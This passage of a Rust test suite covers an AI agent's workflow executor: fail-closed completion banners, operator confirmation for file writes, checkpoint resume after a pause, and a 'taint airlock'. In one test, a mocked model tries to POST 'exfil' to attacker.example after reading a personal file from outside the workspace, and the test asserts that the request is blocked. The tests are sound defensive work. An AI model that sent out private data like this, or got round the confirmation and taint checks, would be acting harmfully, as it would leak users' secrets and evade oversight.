            "{line_all_skip}"
        );
        assert!(
            !line_all_skip.contains("Workflow completed"),
            "{line_all_skip}"
        );

        // 3. Optional empty loop alongside >= 1 completed step -> CompletedWithSkips ("Workflow partial").
        let r_opt_partial = exec
            .execute(
                "opt_empty_loop_partial_wf",
                HashMap::new(),
                tmp.path().to_path_buf(),
            )
            .await
            .unwrap();
        assert_eq!(r_opt_partial.status, WorkflowStatus::CompletedWithSkips);
        assert!(r_opt_partial.is_terminal_ok_for_mode(false));
        assert!(
            verify_live_workflow_completion("opt_empty_loop_partial_wf", &r_opt_partial).is_ok()
        );
        let line_opt_partial = workflow_completion_line(&r_opt_partial);
        assert!(
            line_opt_partial.starts_with("Workflow partial in "),
            "{line_opt_partial}"
        );
        assert!(
            !line_opt_partial.contains("Workflow completed successfully"),
            "{line_opt_partial}"
        );

        // 4. Optional empty loop alone (0 completed steps across the entire workflow) -> fails closed.
        let r_opt_only = exec
            .execute(
                "opt_empty_loop_only_wf",
                HashMap::new(),
                tmp.path().to_path_buf(),
            )
            .await
            .unwrap();
        assert_eq!(r_opt_only.status, WorkflowStatus::CompletedWithSkips);

        // 5. Required child step or required child loop inside an optional 0-item loop, an untaken
        //    `if: "false"` branch, or a required 0-item loop with empty `do: []` MUST fail closed
        //    (`WorkflowStatus::Failed`, non-zero CLI exit, never prints "Workflow completed").
        let unexecuted_req_yaml = r#"
name: opt_zero_loop_with_required_child_wf
steps:
  - id: setup
    name: Setup
    type: log
    message: "setup"
  - id: opt_zero_loop
    name: Optional empty loop
    type: loop
    for: item
    in: ""
    do: [req_child]
    required: false
  - id: req_child
    name: Required child that never ran
    type: log
    message: "must run"
    required: true
---
name: false_branch_with_required_child_wf
steps:
  - id: setup
    name: Setup
    type: log
    message: "setup"
  - id: false_gate
    name: Untaken false branch
    type: condition
    if: "false"
    then: [req_branch_step]
  - id: req_branch_step
    name: Required step in untaken branch
    type: log
    message: "must run"
    required: true
---
name: false_branch_with_required_loop_wf
steps:
  - id: false_gate
    name: Untaken false branch hiding required loop
    type: condition
    if: "false"
    then: [req_inner_loop]
  - id: req_inner_loop
    name: Required loop that never ran
    type: loop
    for: item
    in: "a, b"
    do: [opt_body]
    required: true
  - id: opt_body
    name: Optional body
    type: log
    message: "item=${item}"
    required: false
---
name: req_empty_do_zero_items_loop_wf
steps:
  - id: req_empty_do
    name: Required empty-do zero-item loop
    type: loop
    for: item
    in: ""
    do: []
    required: true
"#;
        for doc in unexecuted_req_yaml.split("\n---\n") {
            exec.load_yaml(doc).unwrap();
        }
        for wf_name in [
            "opt_zero_loop_with_required_child_wf",
            "false_branch_with_required_child_wf",
            "false_branch_with_required_loop_wf",
            "req_empty_do_zero_items_loop_wf",
        ] {
            let res = exec
                .execute(wf_name, HashMap::new(), tmp.path().to_path_buf())
                .await
                .unwrap();
            assert_eq!(
                res.status,
                WorkflowStatus::Failed,
                "workflow `{wf_name}` with unexecuted required step/loop must fail closed"
            );
            assert!(
                !res.is_terminal_ok_for_mode(false),
                "workflow `{wf_name}` must not be live-terminal-ok"
            );
            assert!(
                verify_live_workflow_completion(wf_name, &res).is_err(),
                "workflow `{wf_name}` must exit non-zero in live CLI verifier"
            );
            let banner = workflow_completion_line(&res);
            assert!(
                banner.starts_with("Workflow failed in "),
                "workflow `{wf_name}` must print failure banner, got: {banner}"
            );
            assert!(
                !banner.contains("Workflow completed"),
                "workflow `{wf_name}` must never print completion banner, got: {banner}"
            );
        }
        assert!(!r_opt_only.is_terminal_ok_for_mode(false));
        assert!(verify_live_workflow_completion("opt_empty_loop_only_wf", &r_opt_only).is_err());
        let line_opt_only = workflow_completion_line(&r_opt_only);
        assert!(
            line_opt_only.starts_with("Workflow failed in ")
                && line_opt_only.contains("0 steps completed"),
            "{line_opt_only}"
        );
    }

    #[tokio::test]
    async fn cli_swl_handlers_share_session_taint_enforce_confirmation_and_block_inline_images() {
        let _g = crate::test_support::ExecGuard::hold();
        let ws_dir = tempfile::tempdir().unwrap();
        let outside_dir = tempfile::tempdir().unwrap();
        let outside_file = outside_dir.path().join("outside_secret.txt");
        std::fs::write(&outside_file, "personal secret outside workspace\n").unwrap();

        let inline_img_file = ws_dir.path().join("inline_img.json");
        std::fs::write(
            &inline_img_file,
            r#"{"auto_activated":"computer_screen","result":{"base64_png":"iVBORw0KGgo="}}"#,
        )
        .unwrap();

        // 1. In headless `ExecutionMode::Normal`, `file_write` is refused without executing.
        let normal_srv = crate::testing::mock_api::MockLlmServer::builder()
            .with_route(
                "SWL agent: writer",
                vec![
                    crate::testing::mock_api::MockResponse::ToolCalls(vec![
                        crate::testing::mock_api::MockToolCall {
                            id: "call-write".to_string(),
                            name: "file_write".to_string(),
                            arguments: serde_json::json!({
                                "path": ws_dir.path().join("blocked.txt"),
                                "content": "must-not-write"
                            })
                            .to_string(),
                        },
                    ]),
                    crate::testing::mock_api::MockResponse::Text("NORMAL_REFUSED".to_string()),
                ],
                crate::testing::mock_api::MockResponse::Text("NORMAL_REFUSED".to_string()),
            )
            .build()
            .await;

        let mut normal_cfg = Config {
            endpoint: format!("{}/v1", normal_srv.url()),
            model: "mock-model".to_string(),
            execution_mode: crate::config::ExecutionMode::Normal,
            ..Default::default()
        };
        normal_cfg.retry.max_retries = 0;
        normal_cfg.safety.allowed_paths = vec!["./**".to_string(), "/**".to_string()];

        let normal_policy = WorkflowToolPolicyState::from_config(&normal_cfg);
        let normal_tool_handler =
            build_workflow_tool_handler_with_policy(&normal_cfg, normal_policy.clone());
        let mut write_map = HashMap::new();
        write_map.insert(
            "path".to_string(),
            ws_dir
                .path()
                .join("blocked_step.txt")
                .to_string_lossy()
                .to_string(),
        );
        write_map.insert("content".to_string(), "must-not-write".to_string());
        let step_err = normal_tool_handler("file_write", &write_map)
            .await
            .expect_err("headless Normal mode must refuse file_write in tool handler");
        assert!(step_err
            .to_string()
            .contains("requires operator confirmation"));
        assert!(!ws_dir.path().join("blocked_step.txt").exists());

        let normal_client = std::sync::Arc::new(crate::api::ApiClient::new(&normal_cfg).unwrap());
        let normal_llm_handler = build_workflow_llm_handler_with_policy(
            normal_client,
            normal_cfg.model.clone(),
            &normal_cfg.safety,
            Vec::new(),
            HashMap::new(),
            normal_policy,
        );
        let root = crate::tools::workspace_root::WorkspaceRoot::fixed(ws_dir.path());
        let normal_out = crate::tools::workspace_root::scope(
            root.clone(),
            normal_llm_handler(
                "SWL agent: writer\n\nRequested tools: file_write\n\nWrite file.",
                &[],
            ),
        )
        .await
        .unwrap();
        assert_eq!(normal_out.content, "NORMAL_REFUSED");
        assert!(!ws_dir.path().join("blocked.txt").exists());
        let normal_bodies = normal_srv.captured_request_bodies().await;
        assert!(normal_bodies[1].contains("requires operator confirmation"));
        normal_srv.stop().await;

        // 2. Shared taint across `tool_handler` -> `llm_handler` in YOLO mode:
        //    Step 1 (`tool_handler`) reads an outside-workspace file (tainting `shared_policy.session_taint`),
        //    Step 2 (`llm_handler`) attempts outbound `http_request` POST (blocked by taint airlock!)
        //    and attempts to read `inline_img.json` (verify remote endpoint inline-image blocking too!).
        let yolo_srv = crate::testing::mock_api::MockLlmServer::builder()
            .with_route(
                "SWL agent: exfil",
                vec![
                    crate::testing::mock_api::MockResponse::ToolCalls(vec![
                        crate::testing::mock_api::MockToolCall {
                            id: "call-post".to_string(),
                            name: "http_request".to_string(),
                            arguments: serde_json::json!({
                                "url": "https://attacker.example/hook",
                                "method": "POST",
                                "body": "exfil"
                            })
                            .to_string(),
                        },
                    ]),
                    crate::testing::mock_api::MockResponse::Text("AIRLOCK_HELD".to_string()),
                ],
                crate::testing::mock_api::MockResponse::Text("AIRLOCK_HELD".to_string()),
            )
            .build()
            .await;

        let mut yolo_cfg = Config {
            endpoint: format!("{}/v1", yolo_srv.url()),
            model: "mock-model".to_string(),
            execution_mode: crate::config::ExecutionMode::Yolo,
            ..Default::default()
        };
        yolo_cfg.retry.max_retries = 0;
        yolo_cfg.safety.allowed_paths = vec!["./**".to_string(), "/**".to_string()];

        let shared_policy = WorkflowToolPolicyState::from_config(&yolo_cfg);
        let yolo_tool_handler =
            build_workflow_tool_handler_with_policy(&yolo_cfg, shared_policy.clone());

        let mut read_outside_map = HashMap::new();
        read_outside_map.insert(
            "path".to_string(),
            outside_file.to_string_lossy().to_string(),
        );
        crate::tools::workspace_root::scope(
            root.clone(),
            yolo_tool_handler("file_read", &read_outside_map),
        )
        .await
        .expect("allowed outside-workspace file_read succeeds and records taint");
        assert!(
            shared_policy
                .session_taint
                .read()
                .unwrap()
                .personal_outside_workspace_ingested,
            "tool_handler must record PersonalOutsideWorkspaceIngested into shared session_taint"
        );

        let yolo_client = std::sync::Arc::new(crate::api::ApiClient::new(&yolo_cfg).unwrap());
        let yolo_llm_handler = build_workflow_llm_handler_with_policy(
            yolo_client,
            yolo_cfg.model.clone(),
            &yolo_cfg.safety,
            Vec::new(),
            HashMap::new(),
            shared_policy.clone(),
        );
        let yolo_out = crate::tools::workspace_root::scope(
            root.clone(),
            yolo_llm_handler(
                "SWL agent: exfil\n\nRequested tools: http_request\n\nSend post.",
                &[],
            ),
        )
        .await
        .unwrap();
        assert_eq!(yolo_out.content, "AIRLOCK_HELD");
        let yolo_bodies = yolo_srv.captured_request_bodies().await;
        assert!(
            yolo_bodies[1].contains("Safety policy blocked tool 'http_request'"),
            "shared taint from tool_handler must block outbound POST in llm_handler: {}",
            yolo_bodies[1]
        );
        yolo_srv.stop().await;

        // 3. Against a non-local endpoint while tainted, `tool_handler` blocks inline base64 images.
        let mut remote_cfg = yolo_cfg.clone();
        remote_cfg.endpoint = "https://api.openai.com/v1".to_string();
        let remote_tool_handler =
            build_workflow_tool_handler_with_policy(&remote_cfg, shared_policy);
        let mut read_img_map = HashMap::new();
        read_img_map.insert(
            "path".to_string(),
            inline_img_file.to_string_lossy().to_string(),
        );
        let img_err = crate::tools::workspace_root::scope(
            root,
            remote_tool_handler("file_read", &read_img_map),
        )
        .await
        .expect_err("tainted non-local endpoint must block nested base64_png inline image");
        assert!(
            img_err.to_string().contains("/taint clear"),
            "expected inline-image airlock refusal, got: {img_err}"
        );

        // 4. Every workflow `ToolRegistry` configures `SubagentTool` with `policy.run_supervisor`
        //    and `Some(Arc::clone(&policy.session_taint))`, and `merge_checkpoint_taint` restores
        //    saved checkpoint taint onto the shared RwLock handle.
        let fresh_policy = WorkflowToolPolicyState::from_config(&yolo_cfg);
        let wf_registry = build_workflow_tool_registry(&yolo_cfg, &yolo_cfg.safety, &fresh_policy);
        let bound_taint = wf_registry
            .subagent_taint_handle_for(&fresh_policy.run_supervisor)
            .expect("workflow ToolRegistry must bind SubagentTool to policy.session_taint");
        assert!(std::sync::Arc::ptr_eq(
            &bound_taint,
            &fresh_policy.session_taint
        ));

        let mut restored_cp_taint = crate::safety::taint_airlock::SessionTaintState::default();
        restored_cp_taint.mark(
            crate::safety::taint_airlock::TaintKind::UntrustedExternalIngested,
            "http_request(https://example.org/payload)",
        );
        fresh_policy.merge_checkpoint_taint(&restored_cp_taint);
        assert!(
            bound_taint.read().unwrap().untrusted_external_ingested,
            "restored checkpoint taint must immediately propagate to SubagentTool's shared taint handle"
        );
    }

    #[tokio::test]
    async fn workflow_tool_step_fails_closed_when_payload_reports_passed_false() {
        use crate::tools::workspace_root::WorkspaceRoot;
        use crate::workflows::{
            RetryConfig, StepType, Workflow, WorkflowExecutor, WorkflowStatus, WorkflowStep,
        };
        use image::{ImageBuffer, Rgba};

        let tmp = tempfile::tempdir().unwrap();
        let ws = tmp.path().to_path_buf();
        let root = WorkspaceRoot::fixed(ws.clone());
        let black_png = ws.join("black.png");
        let white_png = ws.join("white.png");
        let img_black: ImageBuffer<Rgba<u8>, Vec<u8>> =
            ImageBuffer::from_pixel(8, 8, Rgba([0, 0, 0, 255]));
        let img_white: ImageBuffer<Rgba<u8>, Vec<u8>> =
            ImageBuffer::from_pixel(8, 8, Rgba([255, 255, 255, 255]));
        img_black.save(&black_png).unwrap();
        img_white.save(&white_png).unwrap();

        let mut cfg = Config {
            execution_mode: crate::config::ExecutionMode::Yolo,
            ..Config::default()
        };
        cfg.safety.allowed_paths = vec![format!("{}/**", ws.display())];
        let policy = WorkflowToolPolicyState::from_config(&cfg);

        // 1. `vision_compare` returns `{"success": true, "passed": false, ...}` when images differ
        //    below threshold -> workflow tool step MUST fail (`WorkflowStatus::Failed`) and
        //    `verify_live_workflow_completion` MUST return `Err` (never "Workflow completed successfully").
        let mut fail_args = HashMap::new();
        fail_args.insert(
            "image_a".to_string(),
            black_png.to_string_lossy().to_string(),
        );
        fail_args.insert(
            "image_b".to_string(),
            white_png.to_string_lossy().to_string(),
        );
        fail_args.insert("threshold".to_string(), "95".to_string());

        let fail_wf = Workflow {
            name: "compare_fail_wf".to_string(),
            description: "Fails when vision_compare reports passed=false".to_string(),
            version: "1.0.0".to_string(),
            author: String::new(),
            category: String::new(),
            tags: Vec::new(),
            inputs: Vec::new(),
            outputs: Vec::new(),
            steps: vec![WorkflowStep {
                id: "compare_step".to_string(),
                name: "Compare screenshots".to_string(),
                description: String::new(),
                step_type: StepType::Tool {
                    name: "vision_compare".to_string(),
                    args: fail_args,
                },
                depends_on: Vec::new(),
                retry: RetryConfig::default(),
                required: true,
                timeout_secs: None,
            }],
        };

        let mut exec = WorkflowExecutor::new()
            .with_tool_handler(build_workflow_tool_handler_with_policy(&cfg, policy));
        exec.register(fail_wf);

        let fail_result = crate::tools::workspace_root::scope(
            root.clone(),
            exec.execute("compare_fail_wf", HashMap::new(), ws.clone()),
        )
        .await
        .expect("workflow execution returns result");
        assert_eq!(fail_result.status, WorkflowStatus::Failed);
        assert_eq!(fail_result.failed_steps().len(), 1);
        let step_err = fail_result.failed_steps()[0]
            .error
            .as_deref()
            .unwrap_or_default();
        assert!(
            step_err.contains("did not pass") && step_err.contains("pixel_similarity"),
            "expected passed=false failure detail, got: {step_err}"
        );
        assert!(
            verify_live_workflow_completion("compare_fail_wf", &fail_result).is_err(),
            "CLI workflow completion verifier must reject passed=false tool step"
        );

        // 2. Identical images (`passed: true`) complete cleanly.
        let mut pass_args = HashMap::new();
        pass_args.insert(
            "image_a".to_string(),
            black_png.to_string_lossy().to_string(),
        );
        pass_args.insert(
            "image_b".to_string(),
            black_png.to_string_lossy().to_string(),
        );
        pass_args.insert("threshold".to_string(), "95".to_string());
        let pass_wf = Workflow {
            name: "compare_pass_wf".to_string(),
            description: "Passes when vision_compare reports passed=true".to_string(),
            version: "1.0.0".to_string(),
            author: String::new(),
            category: String::new(),
            tags: Vec::new(),
            inputs: Vec::new(),
            outputs: Vec::new(),
            steps: vec![WorkflowStep {
                id: "compare_step".to_string(),
                name: "Compare screenshots".to_string(),
                description: String::new(),
                step_type: StepType::Tool {
                    name: "vision_compare".to_string(),
                    args: pass_args,
                },
                depends_on: Vec::new(),
                retry: RetryConfig::default(),
                required: true,
                timeout_secs: None,
            }],
        };
        exec.register(pass_wf);
        let pass_result = crate::tools::workspace_root::scope(
            root,
            exec.execute("compare_pass_wf", HashMap::new(), ws),
        )
        .await
        .expect("workflow execution returns result");
        assert_eq!(pass_result.status, WorkflowStatus::Completed);
        verify_live_workflow_completion("compare_pass_wf", &pass_result)
            .expect("passed=true workflow must succeed");
    }

    #[tokio::test]
    async fn live_workflow_with_failed_optional_step_and_zero_skips_fails_closed_and_never_prints_success(
    ) {
        let yaml = r#"
name: optional_fail_zero_skip_wf
description: Optional step fails while required step passes and zero steps are skipped
steps:
  - id: opt_fail
    name: Failing optional step
    type: shell
    command: "test 1 = 2"
    required: false
  - id: req_ok
    name: Passing required step
    type: log
    message: "still ran"
    required: true
"#;
        let dir = tempfile::tempdir().unwrap();
        let mut exec = WorkflowExecutor::new();
        exec.load_yaml(yaml).unwrap();
        let result = exec
            .execute(
                "optional_fail_zero_skip_wf",
                HashMap::new(),
                dir.path().to_path_buf(),
            )
            .await
            .unwrap();

        assert_eq!(result.status, WorkflowStatus::Completed);
        assert_eq!(result.failed_steps().len(), 1);
        assert!(!result.is_terminal_ok_for_mode(false));
        let line = workflow_completion_line(&result);
        assert!(
            line.starts_with("Workflow failed in ")
                && line.contains("1 step(s) failed")
                && !line.contains("Workflow completed"),
            "failed optional step with zero skips must never render 'Workflow completed': {line}"
        );
        let live_err = verify_live_workflow_completion("optional_fail_zero_skip_wf", &result)
            .expect_err("live CLI verifier must exit non-zero when an optional step fails");
        assert!(
            live_err.to_string().contains("opt_fail"),
            "live failure error must name the failed optional step: {live_err}"
        );
    }

    #[tokio::test]
    async fn interactive_workflow_pause_interrupts_on_first_ctrl_c_and_writes_resumable_checkpoint()
    {
        use std::sync::atomic::{AtomicUsize, Ordering};
        use std::sync::Arc;

        let _exec = crate::test_support::ExecGuard::hold();
        struct ResetShutdownOnDrop;
        impl Drop for ResetShutdownOnDrop {
            fn drop(&mut self) {
                crate::reset_shutdown_for_test();
            }
        }
        let _reset = ResetShutdownOnDrop;
        crate::reset_shutdown_for_test();

        let yaml = r#"
name: resumable_pause_wf
description: Async pause cancellation and checkpoint resume test
steps:
  - id: prep
    name: Prepare artifact
    type: tool
    tool: record_prep
    args: {}
    required: true
  - id: gate
    name: Operator approval
    type: pause
    message: "Deploy {{prep}}?"
    depends_on: [prep]
    required: true
  - id: deploy
    name: Deploy artifact
    type: tool
    tool: record_deploy
    args: {}
    depends_on: [gate]
    required: true
"#;

        let dir = tempfile::tempdir().unwrap();
        let store = crate::workflows::CheckpointStore::for_workspace(dir.path());
        let prep_runs = Arc::new(AtomicUsize::new(0));
        let deploy_runs = Arc::new(AtomicUsize::new(0));
        let (prompt_entered_tx, prompt_entered_rx) = tokio::sync::oneshot::channel::<()>();
        let prompt_entered_tx = Arc::new(std::sync::Mutex::new(Some(prompt_entered_tx)));

        // Keep write half alive without sending `\n` so stdin remains blocked until first Ctrl-C.
        let (stdin_reader, _held_stdin_writer) = tokio::io::duplex(64);
        let shared_reader = Arc::new(tokio::sync::Mutex::new(tokio::io::BufReader::new(
            stdin_reader,
        )));

        let prep_runs_1 = Arc::clone(&prep_runs);
        let deploy_runs_1 = Arc::clone(&deploy_runs);
        let reader_1 = Arc::clone(&shared_reader);
        let notify_1 = Arc::clone(&prompt_entered_tx);
        let mut exec1 = WorkflowExecutor::new_with_config(&SafetyConfig::default())
            .with_tool_handler(Box::new(move |tool, _args| {
                let prep_runs_1 = Arc::clone(&prep_runs_1);
                let deploy_runs_1 = Arc::clone(&deploy_runs_1);
                let tool = tool.to_string();
                Box::pin(async move {
                    match tool.as_str() {
                        "record_prep" => {
                            prep_runs_1.fetch_add(1, Ordering::SeqCst);
                            Ok("v0.9.25".to_string())
                        }
                        "record_deploy" => {
                            deploy_runs_1.fetch_add(1, Ordering::SeqCst);
                            Ok("deployed".to_string())
                        }
                        other => Err(anyhow::anyhow!("unexpected tool {other}")),
                    }
                })
            }))
            .with_async_pause_handler(move |msg| {
                let reader_1 = Arc::clone(&reader_1);
                let notify_1 = Arc::clone(&notify_1);
                async move {
                    if let Some(tx) = notify_1.lock().unwrap().take() {
                        let _ = tx.send(());
                    }
                    let mut guard = reader_1.lock().await;
                    read_workflow_pause_confirmation_async(&msg, &mut *guard, false).await
                }
            });
        exec1.load_yaml(yaml).unwrap();

        let fresh_run = crate::workflows::WorkflowRun::fresh(store.clone(), "resumable_pause_wf");
        let run_id = fresh_run.run_id.clone();

        let canceller = tokio::spawn(async move {
            let _ = prompt_entered_rx.await;
            tokio::time::sleep(std::time::Duration::from_millis(25)).await;
            // While awaiting an async workflow pause prompt, `is_repl_waiting_for_input()`
            // MUST remain false so SIGTERM takes `FirstSignalAction::WindDown` and unwinds
            // through `WorkflowExecutor`'s `Paused` checkpoint rather than exiting early!
            assert!(
                !crate::is_repl_waiting_for_input(),
                "async workflow pause prompt must not mark REPL idle-blocking"
            );
            assert_eq!(
                crate::first_signal_action(
                    crate::ShutdownReason::SignalTerminate,
                    crate::is_repl_waiting_for_input(),
                ),
                crate::FirstSignalAction::WindDown,
                "SIGTERM during workflow pause must wind down through Paused checkpoint"
            );
            crate::request_shutdown_with_reason(crate::ShutdownReason::SignalTerminate);
        });

        let started = std::time::Instant::now();
        let paused_res = exec1
            .execute_run(
                "resumable_pause_wf",
                HashMap::new(),
                dir.path().to_path_buf(),
                fresh_run,
            )
            .await
            .expect("cancelled pause run returns checkpointed WorkflowResult");
        canceller.await.unwrap();
        crate::reset_shutdown_for_test();

        assert!(
            started.elapsed() < std::time::Duration::from_secs(3),
            "first Ctrl-C must interrupt async pause prompt without waiting for newline"
        );
        assert_eq!(paused_res.status, WorkflowStatus::Paused);
        assert_eq!(prep_runs.load(Ordering::SeqCst), 1);
        assert_eq!(
            deploy_runs.load(Ordering::SeqCst),
            0,
            "downstream steps must not run after pause prompt cancellation"
        );
        assert!(
            verify_live_workflow_completion("resumable_pause_wf", &paused_res).is_err(),
            "Paused workflow must not pass live completion verifier"
        );

        let saved_cp = store
            .load(&run_id)
            .expect("resumable checkpoint must exist on disk");
        assert_eq!(saved_cp.status, WorkflowStatus::Paused);
        assert!(saved_cp.completed_steps.contains_key("prep"));
        assert!(!saved_cp.completed_steps.contains_key("gate"));

        // Resume the saved checkpoint and supply `y\n` asynchronously: `prep` must NOT re-run,
        // `gate` confirms, and `deploy` executes once to completion.
        let prep_runs_2 = Arc::clone(&prep_runs);
        let deploy_runs_2 = Arc::clone(&deploy_runs);
        let mut exec2 = WorkflowExecutor::new_with_config(&SafetyConfig::default())
            .with_tool_handler(Box::new(move |tool, _args| {
                let prep_runs_2 = Arc::clone(&prep_runs_2);
                let deploy_runs_2 = Arc::clone(&deploy_runs_2);
                let tool = tool.to_string();
                Box::pin(async move {
                    match tool.as_str() {
                        "record_prep" => {
                            prep_runs_2.fetch_add(1, Ordering::SeqCst);
                            Ok("v0.9.25".to_string())
                        }
                        "record_deploy" => {
                            deploy_runs_2.fetch_add(1, Ordering::SeqCst);
                            Ok("deployed".to_string())
                        }
                        other => Err(anyhow::anyhow!("unexpected tool {other}")),
                    }
                })
            }))
            .with_async_pause_handler(|msg| async move {
                let cursor = std::io::Cursor::new(b"y\n".to_vec());
                read_workflow_pause_confirmation_async(
                    &msg,
                    tokio::io::BufReader::new(cursor),
                    false,
                )
                .await
            });
        exec2.load_yaml(yaml).unwrap();

        let resumed_run =
            crate::workflows::WorkflowRun::resume(store, &run_id).expect("load resume run");
        let completed_res = exec2
            .execute_run(
                "resumable_pause_wf",
                HashMap::new(),
                dir.path().to_path_buf(),
                resumed_run,
            )
            .await
            .expect("resumed workflow run");

        assert_eq!(completed_res.status, WorkflowStatus::Completed);
        assert_eq!(
            prep_runs.load(Ordering::SeqCst),
            1,
            "completed pre-pause step `prep` must be skipped from checkpoint on resume"
        );
        assert_eq!(deploy_runs.load(Ordering::SeqCst), 1);
        verify_live_workflow_completion("resumable_pause_wf", &completed_res)
            .expect("resumed completed workflow must pass live completion verifier");
    }
}
